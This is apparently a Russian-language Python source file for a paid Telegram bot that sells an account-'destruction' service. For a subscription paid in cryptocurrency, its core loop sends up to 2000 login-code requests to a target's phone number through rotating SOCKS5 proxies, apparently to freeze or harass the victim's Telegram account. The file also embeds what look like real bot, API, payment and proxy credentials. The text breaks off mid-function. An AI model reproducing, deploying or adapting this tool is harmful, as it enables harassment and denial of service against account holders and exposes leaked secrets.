#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram
#@fuckanarche Telegram







import aiosqlite
import asyncio
import logging
from logging.handlers import RotatingFileHandler
import os
import random
import re
from datetime import datetime, timedelta
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import FloodWaitError, SessionPasswordNeededError, PhoneNumberInvalidError
from telebot.async_telebot import AsyncTeleBot
from telebot import types
import time
from pyCryptoPayAPI import pyCryptoPayAPI
import pytz
import psutil

# Настройка логирования
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        RotatingFileHandler('bot.log', maxBytes=10*1024*1024, backupCount=5),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

user_states = {}  # Состояния пользователей
active_freezes = {}  # Активные попытки входа
last_reports = {}  # Хранение последнего отчёта для каждого пользователя

# Конфигурация бота
class Config:
    TOKEN = os.getenv("BOT_TOKEN", "7536444674:AAHBC2HWnHF0GRy36R2GJzlndgv9cz3HlbE")
    ADMINS = [int(x) for x in os.getenv("8368405880","6506072969").split(",")]
    API_ID = int(os.getenv("API_ID", "25874957"))
    API_HASH = os.getenv("API_HASH", "c89ef6fd9ba5c8a479abb1f4d2de248d")
    LOG_CHAT = int(os.getenv("LOG_CHAT", "-5130087303")) 
    CHANNEL_ID = int(os.getenv("CHANNEL_ID", "-1003766630020"))
    BOT_NAME = os.getenv("BOT_NAME", "Сервер Скотов")
    CHANNEL_LINK = os.getenv("CHANNEL_LINK", "https://t.me/server_skotov")
    ADMIN_USERNAME = os.getenv("ADMIN_USERNAME", "@hautsnoser")
    DOCUMENTATION = os.getenv("DOCUMENTATION", "@hautsnoser")
    CRYPTOBOT_TOKEN = os.getenv("CRYPTOBOT_TOKEN", "498252:AAAkiKXKicKPZNP7633q3fixmS8fjSHEzbh")
    PRICES = {'infinity': float(os.getenv("PRICE_INFINITY", "3"))}
    FREEZE_DELAY = {'min': float(os.getenv("FREEZE_MIN_DELAY", "0.5")), 'max': float(os.getenv("FREEZE_MAX_DELAY", "1.0"))}
    FREEZE_COOLDOWN = int(os.getenv("FREEZE_COOLDOWN", "300"))
    PROXIES = [
        {'host': '198.23.239.134', 'port': 6540, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '207.244.217.165', 'port': 6712, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '107.172.163.27', 'port': 6543, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '23.94.138.75', 'port': 6349, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '216.10.27.159', 'port': 6837, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '136.0.207.84', 'port': 6661, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '64.64.118.149', 'port': 6732, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '142.147.128.93', 'port': 6593, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '104.239.105.125', 'port': 6655, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'},
        {'host': '173.0.9.70', 'port': 5653, 'type': 'socks5', 'username': 'xzshpymm', 'password': '2nt52gs829vb'}
    ]  # Подключены твои прокси

config = Config()
bot = AsyncTeleBot(config.TOKEN)
crypto = pyCryptoPayAPI(api_token=config.CRYPTOBOT_TOKEN)

# Инициализация базы данных
async def init_db():
    async with aiosqlite.connect('users.db', timeout=10) as db:
        await db.execute('''CREATE TABLE IF NOT EXISTS users
                          (user_id INTEGER PRIMARY KEY,
                           subscribe TEXT,
                           freezes INTEGER DEFAULT 0,
                           last_freeze INTEGER DEFAULT 0,
                           last_report TEXT)''')
        await db.execute('''CREATE TABLE IF NOT EXISTS payments
                          (invoice_id TEXT PRIMARY KEY,
                           user_id INTEGER,
                           amount REAL,
                           status TEXT,
                           timestamp TEXT,
                           days INTEGER)''')
        await db.execute('''CREATE TABLE IF NOT EXISTS freezes
                          (id INTEGER PRIMARY KEY AUTOINCREMENT,
                           user_id INTEGER,
                           target TEXT,
                           success INTEGER,
                           timestamp TEXT)''')
        await db.execute("CREATE INDEX IF NOT EXISTS idx_user_id ON users(user_id)")
        await db.execute("CREATE INDEX IF NOT EXISTS idx_invoice_id ON payments(invoice_id)")
        await db.execute('''CREATE TABLE IF NOT EXISTS settings
                          (id INTEGER PRIMARY KEY,
                           freeze_min_delay REAL,
                           freeze_max_delay REAL,
                           freeze_cooldown INTEGER)''')
        cursor = await db.execute("SELECT COUNT(*) FROM settings")
        count = (await cursor.fetchone())[0]
        if count == 0:
            await db.execute('''INSERT INTO settings (id, freeze_min_delay, freeze_max_delay, freeze_cooldown)
                             VALUES (?, ?, ?, ?)''',
                            (1, config.FREEZE_DELAY['min'], config.FREEZE_DELAY['max'], config.FREEZE_COOLDOWN))
        await db.commit()
        logger.info("База данных инициализирована")

# Загрузка настроек задержек
async def load_freeze_delays():
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT freeze_min_delay, freeze_max_delay, freeze_cooldown FROM settings WHERE id = 1")
        result = await cursor.fetchone()
        if result:
            config.FREEZE_DELAY['min'] = result[0]
            config.FREEZE_DELAY['max'] = result[1]
            config.FREEZE_COOLDOWN = result[2]
        logger.info(f"Загружены задержки: freeze={config.FREEZE_DELAY}, cooldown={config.FREEZE_COOLDOWN}")

# Проверка подписки на канал
async def check_channel_subscription(user_id):
    try:
        member = await bot.get_chat_member(config.CHANNEL_ID, user_id)
        logger.info(f"Проверка подписки для user_id={user_id}: статус={member.status}")
        return member.status in ['member', 'administrator', 'creator']
    except Exception as e:
        logger.error(f"Ошибка при проверке подписки для user_id={user_id}: {e}")
        return False

# Запрос на подписку
async def prompt_subscription(message, callback_data=None):
    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("Подписаться на канал", url=config.CHANNEL_LINK),
        types.InlineKeyboardButton("Проверить подписку", callback_data=f"check_sub_{callback_data or 'menu'}")
    )
    try:
        if callback_data:
            await bot.edit_message_text(
                f"Для использования бота подпишитесь на канал: {config.CHANNEL_LINK}",
                message.chat.id,
                message.message_id,
                parse_mode="Markdown",
                reply_markup=markup
            )
        else:
            await bot.reply_to(
                message,
                f"Для использования бота подпишитесь на канал: {config.CHANNEL_LINK}",
                parse_mode="Markdown",
                reply_markup=markup
            )
        logger.info(f"Отправлен запрос на подписку для user_id={message.from_user.id}")
    except Exception as e:
        logger.error(f"Ошибка при отправке запроса на подписку для user_id={message.from_user.id}: {e}")

# Попытка входа через одну сессию
async def send_report(session_id, phone_number, proxy=None):
    logger.info(f"Попытка входа #{session_id} на номер {phone_number}, proxy={proxy}")
    try:
        async with asyncio.timeout(5):
            proxy_params = None
            if proxy:
                proxy_params = {
                    'proxy_type': proxy['type'],
                    'addr': proxy['host'],
                    'port': proxy['port'],
                    'username': proxy.get('username'),
                    'password': proxy.get('password')
                }
            client = TelegramClient(
                StringSession(),
                config.API_ID,
                config.API_HASH,
                proxy=proxy_params if proxy_params else None
            )
            try:
                await client.connect()
                await client.sign_in(phone=phone_number)
                logger.info(f"Успешный запрос кода для {phone_number} в попытке #{session_id}")
                return True, "Операция успешна"
            except PhoneNumberInvalidError:
                logger.error(f"Неверный номер телефона {phone_number} в попытке #{session_id}")
                return False, "Неверный формат номера телефона"
            except SessionPasswordNeededError:
                logger.warning(f"Требуется двухфакторная аутентификация для {phone_number} в попытке #{session_id}")
                return False, "Операция невозможна из-за двухфакторной аутентификации"
            except FloodWaitError as e:
                logger.warning(f"Попытка #{session_id} получила FloodWaitError, ожидание {e.seconds} секунд")
                await asyncio.sleep(e.seconds + 1)
                return False, f"Операция заблокирована Telegram (FloodWaitError: ожидание {e.seconds} секунд)"
            except asyncio.TimeoutError:
                logger.error(f"Тайм-аут при попытке входа для {phone_number} в попытке #{session_id}")
                return False, "Тайм-аут операции"
            except Exception as e:
                logger.error(f"Непредвиденная ошибка в попытке #{session_id} для {phone_number}: {e}")
                return False, f"Непредвиденная ошибка: {str(e)}"
            finally:
                try:
                    await client.disconnect()
                except Exception as disconnect_error:
                    logger.error(f"Ошибка при отключении попытки #{session_id}: {disconnect_error}")
    except asyncio.TimeoutError:
        logger.error(f"Тайм-аут при попытке входа для {phone_number} в попытке #{session_id}")
        return False, "Тайм-аут операции"
    except Exception as e:
        logger.error(f"Непредвиденная ошибка в попытке #{session_id} для {phone_number}: {e}")
        return False, f"Непредвиденная ошибка: {str(e)}"

# Запуск уничтожений
async def run_destroy(user_id, phone_number, message_id, total_sessions=2000):
    active_freezes[user_id] = {'running': True, 'message_id': message_id}
    
    proxies = config.PROXIES if config.PROXIES else [None]
    if not config.PROXIES:
        logger.warning("Список прокси пуст. Работа без прокси увеличивает риск FloodWaitError.")
    
    total_success = 0
    session_statuses = []
    logger.info(f"Начало попытки входа для user_id={user_id}: номер={phone_number}, попыток={total_sessions}")
    
    batch_size = 5
    session_id = 0
    while session_id < total_sessions and (user_id in active_freezes and active_freezes[user_id]['running']):
        batch = list(range(session_id, min(session_id + batch_size, total_sessions)))
        tasks = [
            send_report(j + 1, phone_number, random.choice(proxies))
            for j in batch
        ]
        start_time = time.time()
        results = await asyncio.gather(*tasks, return_exceptions=True)
        
        for j, result in enumerate(results):
            session_id = batch[j] + 1
            if isinstance(result, Exception):
                session_statuses.append(f"Уничтожение #{session_id}: Не работает (Ошибка: {str(result)})")
                logger.error(f"Ошибка в попытке #{session_id}: {result}")
            else:
                success, status_message = result
                session_statuses.append(f"Уничтожение #{session_id}: {status_message}")
                if success:
                    total_success += 1
        
        try:
            progress_percent = min(int(session_id / total_sessions * 100), 100)
            await bot.edit_message_text(
                f"Уничтожение в процессе\n"
                f"Номер: {phone_number}\n"
                f"Уничтожений: {session_id}/{total_sessions}\n"
                f"Успешных: {total_success}\n"
                f"Прогресс: {progress_percent}%",
                user_id,
                message_id,
                parse_mode="Markdown"
            )
            logger.debug(f"Обновлен прогресс для user_id={user_id}: попытка {session_id}/{total_sessions}, {progress_percent}%")
        except Exception as e:
            logger.error(f"Ошибка обновления прогресса для user_id={user_id}: {e}")
        
        elapsed = time.time() - start_time
        delay = random.uniform(config.FREEZE_DELAY['min'], config.FREEZE_DELAY['max'])
        if elapsed < delay:
            await asyncio.sleep(delay - elapsed)
    
    # Сохранение отчета
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"destroy_report_{user_id}_{timestamp}.txt"
    report_sent = False
    try:
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(f"Отчет по уничтожению для номера: {phone_number}\n")
            f.write(f"Пользователь: {user_id}\n")
            f.write(f"Время: {datetime.now(pytz.timezone('Europe/Moscow')).strftime('%Y-%m-%d %H:%M:%S MSK')}\n")
            f.write(f"Всего уничтожений: {session_id}\n")
            f.write(f"Успешных уничтожений: {total_success}\n\n")
            f.write("Статус каждого уничтожения:\n")
            for status in session_statuses:
                f.write(f"{status}\n")
        logger.info(f"Создан файл отчета {filename} для user_id={user_id}")
        
        # Сохраняем путь к последнему отчёту
        last_reports[user_id] = filename
        async with aiosqlite.connect('users.db', timeout=10) as db:
            await db.execute("UPDATE users SET last_report = ? WHERE user_id = ?", (filename, user_id))
            await db.commit()
    except Exception as e:
        logger.error(f"Ошибка при создании файла отчета {filename} для user_id={user_id}: {e}")
        try:
            await bot.edit_message_text(
                f"Уничтожение завершено!\n\n"
                f"Номер: {phone_number}\n"
                f"Успешных уничтожений: {total_success} из {session_id} уничтожений\n"
                f"Ошибка: Не удалось создать отчёт. Свяжитесь с {config.ADMIN_USERNAME}.",
                user_id,
                message_id,
                parse_mode="Markdown"
            )
            logger.error(f"Уведомление об ошибке создания отчета отправлено пользователю user_id={user_id}")
            return
        except Exception as e:
            logger.error(f"Ошибка при отправке уведомления об ошибке создания отчета для user_id={user_id}: {e}")
            return
    
    # Попытка отправки отчета (до 3 раз)
    for attempt in range(1, 4):
        try:
            with open(filename, 'rb') as f:
                await bot.send_document(user_id, f, caption=f"Отчет по уничтожению для {phone_number}")
            logger.info(f"Отправлен файл отчета {filename} пользователю user_id={user_id} с попытки {attempt}")
            report_sent = True
            break
        except Exception as e:
            logger.error(f"Ошибка при отправке файла отчета {filename} пользователю user_id={user_id} (попытка {attempt}): {e}")
            if attempt < 3:
                await asyncio.sleep(2)
            continue
    
    # Удаление файла только после успешной отправки
    if report_sent:
        try:
            os.remove(filename)
            logger.info(f"Удален временный файл {filename}")
            async with aiosqlite.connect('users.db', timeout=10) as db:
                await db.execute("UPDATE users SET last_report = NULL WHERE user_id = ?", (user_id,))
                await db.commit()
            del last_reports[user_id]
        except Exception as e:
            logger.error(f"Ошибка при удалении временного файла {filename}: {e}")
    else:
        try:
            await bot.send_message(
                user_id,
                f"Ошибка: Не удалось отправить отчёт для {phone_number}. Используйте /resend_report для повторной отправки или свяжитесь с {config.ADMIN_USERNAME}.",
                parse_mode="Markdown"
            )
            logger.error(f"Не удалось отправить отчет {filename} пользователю user_id={user_id} после 3 попыток")
        except Exception as e:
            logger.error(f"Ошибка при отправке уведомления об ошибке отправки отчета для user_id={user_id}: {e}")
    
    if user_id in active_freezes:
        try:
            await bot.edit_message_text(
                f"Уничтожение завершено!\n\n"
                f"Номер: {phone_number}\n"
                f"Успешных уничтожений: {total_success} из {session_id} уничтожений\n"
                f"{'Отчет отправлен вам в виде файла' if report_sent else 'Ошибка отправки отчёта. Используйте /resend_report.'}",
                user_id,
                message_id,
                parse_mode="Markdown"
            )
            logger.info(f"Попытка входа завершена для user_id={user_id}: {total_success} успешных попыток")
        except Exception as e:
            logger.error(f"Ошибка при отправке финального сообщения для user_id={user_id}: {e}")
        
        try:
            await log_freeze(user_id, phone_number, total_success)
            log_msg = (
                f"Подробный отчет по попытке входа\n\n"
                f"Пользователь: `{user_id}`\n"
                f"Номер: `{phone_number}`\n"
                f"Успешных попыток: `{total_success}`\n"
                f"Время: `{datetime.now(pytz.timezone('Europe/Moscow')).strftime('%Y-%m-%d %H:%M:%S MSK')}`\n"
                f"Отчет отправлен: {report_sent}\n\n"
                f"Статус попыток:\n"
            )
            for status in session_statuses:
                log_msg += f"{status}\n"
            await bot.send_message(config.LOG_CHAT, log_msg, parse_mode="Markdown")
            logger.info(f"Записан подробный отчет о статусах попыток для user_id={user_id}, report_sent={report_sent}")
        except Exception as e:
            logger.error(f"Ошибка при логировании попытки входа для user_id={user_id}: {e}")
        
        active_freezes.pop(user_id, None)
    else:
        logger.info(f"Попытка входа была прервана для user_id={user_id}")

# Логирование попытки входа
async def log_freeze(user_id, target, success):
    msk_tz = pytz.timezone('Europe/Moscow')
    msk_time = datetime.now(msk_tz).strftime("%Y-%m-%d %H:%M:%S MSK")
    
    async with aiosqlite.connect('users.db', timeout=10) as db:
        await db.execute(
            "INSERT INTO freezes (user_id, target, success, timestamp) VALUES (?, ?, ?, ?)",
            (user_id, target, success, msk_time)
        )
        await db.commit()
    
    log_msg = (
        f"Результат попытки входа\n\n"
        f"Пользователь: `{user_id}`\n"
        f"Номер телефона: `{target}`\n"
        f"Успешных попыток: `{success}`\n"
        f"Время: `{msk_time}`"
    )
    try:
        await bot.send_message(config.LOG_CHAT, log_msg, parse_mode="Markdown")
        logger.info(f"Отправлен лог попытки входа для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при отправке лога попытки входа в LOG_CHAT: {e}")

# Проверка активной подписки
async def check_subscription(user_id):
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT subscribe FROM users WHERE user_id = ?", (user_id,))
        result = await cursor.fetchone()
        if not result:
            return False
        try:
            subscribe_date = datetime.strptime(result[0], "%Y-%m-%d %H:%M:%S")
            is_active = subscribe_date > datetime.now()
        except (ValueError, TypeError):
            is_active = False
        return is_active

# Проверка кулдауна
async def can_freeze(user_id):
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT last_freeze FROM users WHERE user_id = ?", (user_id,))
        result = await cursor.fetchone()
        if not result:
            return False
        last_freeze = result[0]
        return time.time() - last_freeze > config.FREEZE_COOLDOWN

# Обновление времени последней попытки
async def update_last_freeze(user_id):
    async with aiosqlite.connect('users.db', timeout=10) as db:
        await db.execute("UPDATE users SET last_freeze = ? WHERE user_id = ?", (int(time.time()), user_id))
        await db.commit()

# Подсчет пользователей
async def count_users():
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT COUNT(*) FROM users")
        total_users = (await cursor.fetchone())[0]
    return total_users

# Подсчет пользователей с подпиской
async def count_subscribed_users():
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT COUNT(*) FROM users WHERE subscribe > ?", (datetime.now().strftime("%Y-%m-%d %H:%M:%S"),))
        subscribed_users = (await cursor.fetchone())[0]
    return subscribed_users

# Подсчет попыток входа
async def count_freezes():
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT COUNT(*) FROM freezes WHERE success > 0")
        successful_freezes = (await cursor.fetchone())[0]
        cursor = await db.execute("SELECT COUNT(*) FROM freezes WHERE success = 0")
        failed_freezes = (await cursor.fetchone())[0]
    return successful_freezes, failed_freezes

# Главное меню
main_menu = types.InlineKeyboardMarkup(row_width=2)
main_menu.add(
    types.InlineKeyboardButton("Мой профиль", callback_data='profile'),
    types.InlineKeyboardButton("Магазин", callback_data='shop'),
    types.InlineKeyboardButton("Запустить уничтожение", callback_data='regular_destroy')
)

# Кнопка "Назад"
back_button = types.InlineKeyboardButton("Назад", callback_data='back_to_menu')
back_markup = types.InlineKeyboardMarkup()
back_markup.add(back_button)

# Меню магазина
shop_markup = types.InlineKeyboardMarkup(row_width=1)
shop_markup.add(
    types.InlineKeyboardButton(f"Навсегда — {config.PRICES['infinity']}$", callback_data='sub_inf')
)
shop_markup.add(back_button)

# Меню админа
admin_markup = types.InlineKeyboardMarkup(row_width=2)
admin_markup.add(
    types.InlineKeyboardButton("Рассылка", callback_data='admin_broadcast'),
    types.InlineKeyboardButton("Выдать подписку", callback_data='admin_give_sub'),
    types.InlineKeyboardButton("Сбросить подписку", callback_data='admin_remove_sub'),
    types.InlineKeyboardButton("Настроить задержки", callback_data='admin_set_delays'),
    types.InlineKeyboardButton("Статистика", callback_data='admin_stats')
)
admin_markup.add(back_button)

# Команда /start
@bot.message_handler(commands=['start'])
async def start(message):
    user_id = message.from_user.id
    async with aiosqlite.connect('users.db', timeout=10) as db:
        await db.execute("INSERT OR IGNORE INTO users (user_id, subscribe) VALUES (?, ?)",
                        (user_id, "2000-01-01 00:00:00"))
        await db.commit()
    
    if not await check_channel_subscription(user_id):
        await prompt_subscription(message)
        return
    
    try:
        await bot.reply_to(
            message,
            f"{config.BOT_NAME} — Главное меню\n\n",
            parse_mode="Markdown",
            reply_markup=main_menu
        )
        logger.info(f"Отправлено приветственное сообщение для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при отправке приветственного сообщения для user_id={user_id}: {e}")

# Команда /admin
@bot.message_handler(commands=['admin'])
async def admin_panel(message):
    user_id = message.from_user.id
    if user_id not in config.ADMINS:
        await bot.reply_to(message, "У вас нет доступа к админ-панели!")
        return
    try:
        await bot.reply_to(
            message,
            "Админ-панель",
            parse_mode="Markdown",
            reply_markup=admin_markup
        )
        logger.info(f"Открыта админ-панель для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при открытии админ-панели для user_id={user_id}: {e}")

# Команда /resend_report
@bot.message_handler(commands=['resend_report'])
async def resend_report(message):
    user_id = message.from_user.id
    if not await check_channel_subscription(user_id):
        await prompt_subscription(message)
        return
    if not await check_subscription(user_id):
        await bot.reply_to(message, "Ваша подписка не активна! Купите подписку в магазине.")
        return
    
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT last_report FROM users WHERE user_id = ?", (user_id,))
        result = await cursor.fetchone()
        filename = result[0] if result and result[0] else None
    
    if not filename or not os.path.exists(filename):
        await bot.reply_to(message, "Последний отчёт не найден. Запустите новое уничтожение.")
        logger.info(f"Попытка повторной отправки отчета для user_id={user_id}: файл не найден")
        return
    
    for attempt in range(1, 4):
        try:
            with open(filename, 'rb') as f:
                await bot.send_document(user_id, f, caption="Повторная отправка последнего отчёта")
            logger.info(f"Повторно отправлен файл отчета {filename} пользователю user_id={user_id} с попытки {attempt}")
            try:
                os.remove(filename)
                async with aiosqlite.connect('users.db', timeout=10) as db:
                    await db.execute("UPDATE users SET last_report = NULL WHERE user_id = ?", (user_id,))
                    await db.commit()
                if user_id in last_reports:
                    del last_reports[user_id]
                logger.info(f"Удален временный файл {filename} после повторной отправки")
            except Exception as e:
                logger.error(f"Ошибка при удалении файла {filename} после повторной отправки: {e}")
            return
        except Exception as e:
            logger.error(f"Ошибка при повторной отправке файла отчета {filename} пользователю user_id={user_id} (попытка {attempt}): {e}")
            if attempt < 3:
                await asyncio.sleep(2)
            continue
    
    await bot.reply_to(
        message,
        f"Ошибка: Не удалось отправить отчёт. Файл сохранён: {filename}. Свяжитесь с {config.ADMIN_USERNAME}.",
        parse_mode="Markdown"
    )
    logger.error(f"Не удалось повторно отправить отчет {filename} пользователю user_id={user_id} после 3 попыток")

# Проверка подписки через callback
@bot.callback_query_handler(func=lambda call: call.data.startswith('check_sub_'))
async def check_subscription_callback(call):
    user_id = call.from_user.id
    callback_data = call.data.split('_')[-1]
    if await check_channel_subscription(user_id):
        try:
            if callback_data == 'menu':
                await bot.edit_message_text(
                    f"{config.BOT_NAME} — Главное меню\n\n",
                    call.message.chat.id,
                    call.message.message_id,
                    parse_mode="Markdown",
                    reply_markup=main_menu
                )
            elif callback_data == 'profile':
                is_active = await check_subscription(user_id)
                async with aiosqlite.connect('users.db', timeout=10) as db:
                    cursor = await db.execute("SELECT subscribe FROM users WHERE user_id = ?", (user_id,))
                    result = await cursor.fetchone()
                    subscribe_date = result[0] if result else "2000-01-01 00:00:00"
                    try:
                        subscribe_date = datetime.strptime(subscribe_date, "%Y-%m-%d %H:%M:%S")
                        status = f"Активна до {subscribe_date.strftime('%Y-%m-%d')}" if is_active else "Не активна"
                    except (ValueError, TypeError):
                        status = "Не активна"
                await bot.edit_message_text(
                    f"Ваш профиль\n\n"
                    f"ID: `{user_id}`\n"
                    f"Подписка: {status}",
                    call.message.chat.id,
                    call.message.message_id,
                    parse_mode="Markdown",
                    reply_markup=back_markup
                )
            elif callback_data == 'shop':
                await bot.edit_message_text(
                    f"Магазин подписок\n\n"
                    f"Навсегда — {config.PRICES['infinity']}$",
                    call.message.chat.id,
                    call.message.message_id,
                    parse_mode="Markdown",
                    reply_markup=shop_markup
                )
            elif callback_data == 'regular_destroy':
                is_active = await check_subscription(user_id)
                if not is_active:
                    await bot.answer_callback_query(call.id, "Ваша подписка не активна! Купите подписку в магазине.")
                    return
                if not await can_freeze(user_id):
                    await bot.answer_callback_query(call.id, f"Подождите {config.FREEZE_COOLDOWN} секунд перед следующим уничтожением!")
                    return
                user_states[user_id] = {'action': 'awaiting_destroy_count'}
                await bot.edit_message_text(
                    f"Уничтожение\n\n"
                    f"Введите количество уничтожений (например, 2000):",
                    call.message.chat.id,
                    call.message.message_id,
                    parse_mode="Markdown",
                    reply_markup=back_markup
                )
            logger.info(f"Подписка подтверждена для user_id={user_id}, действие: {callback_data}")
        except Exception as e:
            logger.error(f"Ошибка после проверки подписки для user_id={user_id}, действие: {callback_data}: {e}")
    else:
        await bot.answer_callback_query(call.id, "Вы не подписаны на канал! Подпишитесь и попробуйте снова.")

# Обработчик профиля
@bot.callback_query_handler(func=lambda call: call.data == 'profile')
async def profile(call):
    user_id = call.from_user.id
    if not await check_channel_subscription(user_id):
        await prompt_subscription(call.message, 'profile')
        return
    is_active = await check_subscription(user_id)
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT subscribe FROM users WHERE user_id = ?", (user_id,))
        result = await cursor.fetchone()
        subscribe_date = result[0] if result else "2000-01-01 00:00:00"
        try:
            subscribe_date = datetime.strptime(subscribe_date, "%Y-%m-%d %H:%M:%S")
            status = f"Активна до {subscribe_date.strftime('%Y-%m-%d')}" if is_active else "Не активна"
        except (ValueError, TypeError):
            status = "Не активна"
    try:
        await bot.edit_message_text(
            f"Ваш профиль\n\n"
            f"ID: `{user_id}`\n"
            f"Подписка: {status}",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Отправлен профиль для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при отправке профиля для user_id={user_id}: {e}")

# Обработчик магазина
@bot.callback_query_handler(func=lambda call: call.data == 'shop')
async def shop(call):
    user_id = call.from_user.id
    if not await check_channel_subscription(user_id):
        await prompt_subscription(call.message, 'shop')
        return
    try:
        await bot.edit_message_text(
            f"Магазин подписок\n\n"
            f"Навсегда — {config.PRICES['infinity']}$",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=shop_markup
        )
        logger.info(f"Отправлен магазин для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при отправке магазина для user_id={user_id}: {e}")

# Обработчик покупки подписки
@bot.callback_query_handler(func=lambda call: call.data == 'sub_inf')
async def process_subscription(call):
    user_id = call.from_user.id
    if not await check_channel_subscription(user_id):
        await prompt_subscription(call.message, 'sub_inf')
        return
    price = config.PRICES['infinity']
    period = "Навсегда"
    days = 3650
    try:
        invoice = crypto.create_invoice(asset='USDT', amount=price)
        invoice_id = invoice['invoice_id']
        pay_url = invoice['pay_url']
        
        async with aiosqlite.connect('users.db', timeout=10) as db:
            await db.execute(
                "INSERT INTO payments (invoice_id, user_id, amount, days, status, timestamp) VALUES (?, ?, ?, ?, ?, ?)",
                (invoice_id, user_id, price, days, 'created', datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
            )
            await db.commit()
        
        markup = types.InlineKeyboardMarkup()
        markup.add(
            types.InlineKeyboardButton("Оплатить", url=pay_url),
            types.InlineKeyboardButton("Проверить оплату", callback_data=f'check_{invoice_id}')
        )
        markup.add(back_button)
        await bot.edit_message_text(
            f"Оплата подписки\n\n"
            f"Тип: {period}\n"
            f"Сумма: {price}$\n"
            f"ID платежа: `{invoice_id}`\n\n"
            f"1. Нажмите 'Оплатить'\n"
            f"2. После оплаты нажмите 'Проверить'",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=markup
        )
        logger.info(f"Отправлен счет на оплату для user_id={user_id}, invoice_id={invoice_id}")
    except Exception as e:
        logger.error(f"Ошибка при создании счета для user_id={user_id}: {e}")
        await bot.answer_callback_query(call.id, "Ошибка при создании платежа! Попробуйте позже.")

# Проверка оплаты
@bot.callback_query_handler(func=lambda call: call.data.startswith('check_'))
async def check_payment(call):
    user_id = call.from_user.id
    if not await check_channel_subscription(user_id):
        await prompt_subscription(call.message, call.data)
        return
    invoice_id = call.data.split('_')[1]
    async with aiosqlite.connect('users.db', timeout=10) as db:
        cursor = await db.execute("SELECT user_id, days, amount FROM payments WHERE invoice_id = ?", (invoice_id,))
        payment = await cursor.fetchone()
        if not payment:
            await bot.answer_callback_query(call.id, "Платеж не найден!")
            return
        user_id, days, amount = payment
        try:
            invoice = crypto.get_invoices(invoice_ids=invoice_id)
            status = invoice['items'][0]['status']
            if status == "paid":
                await db.execute("UPDATE payments SET status = ? WHERE invoice_id = ?", ('paid', invoice_id))
                await db.execute("INSERT OR IGNORE INTO users (user_id, subscribe) VALUES (?, ?)",
                                (user_id, "2000-01-01 00:00:00"))
                cursor = await db.execute("SELECT subscribe FROM users WHERE user_id = ?", (user_id,))
                current_sub = (await cursor.fetchone())[0]
                try:
                    current_date = datetime.strptime(current_sub, "%Y-%m-%d %H:%M:%S")
                    new_date = current_date + timedelta(days=days) if current_date > datetime.now() else datetime.now() + timedelta(days=days)
                except (ValueError, TypeError):
                    new_date = datetime.now() + timedelta(days=days)
                await db.execute("UPDATE users SET subscribe = ? WHERE user_id = ?",
                                (new_date.strftime("%Y-%m-%d %H:%M:%S"), user_id))
                await db.commit()
                await bot.edit_message_text(
                    f"Оплата подтверждена!\n\n"
                    f"Тип: Подписка\n"
                    f"Сумма: {amount}$",
                    call.message.chat.id,
                    call.message.message_id,
                    parse_mode="Markdown",
                    reply_markup=back_markup
                )
                await bot.send_message(
                    config.LOG_CHAT,
                    f"Новая оплата\n\n"
                    f"Пользователь: `{user_id}`\n"
                    f"Сумма: {amount}$\n"
                    f"Тип: Подписка на {days} дней\n"
                    f"ID платежа: `{invoice_id}`",
                    parse_mode="Markdown"
                )
                logger.info(f"Подтверждена оплата для user_id={user_id}, invoice_id={invoice_id}")
            else:
                await bot.answer_callback_query(call.id, "Оплата не получена! Попробуйте снова.")
        except Exception as e:
            logger.error(f"Ошибка при проверке оплаты для user_id={user_id}, invoice_id={invoice_id}: {e}")
            await bot.answer_callback_query(call.id, "Ошибка при проверке платежа! Попробуйте позже.")

# Запуск уничтожения
@bot.callback_query_handler(func=lambda call: call.data == 'regular_destroy')
async def start_destroy(call):
    user_id = call.from_user.id
    if not await check_channel_subscription(user_id):
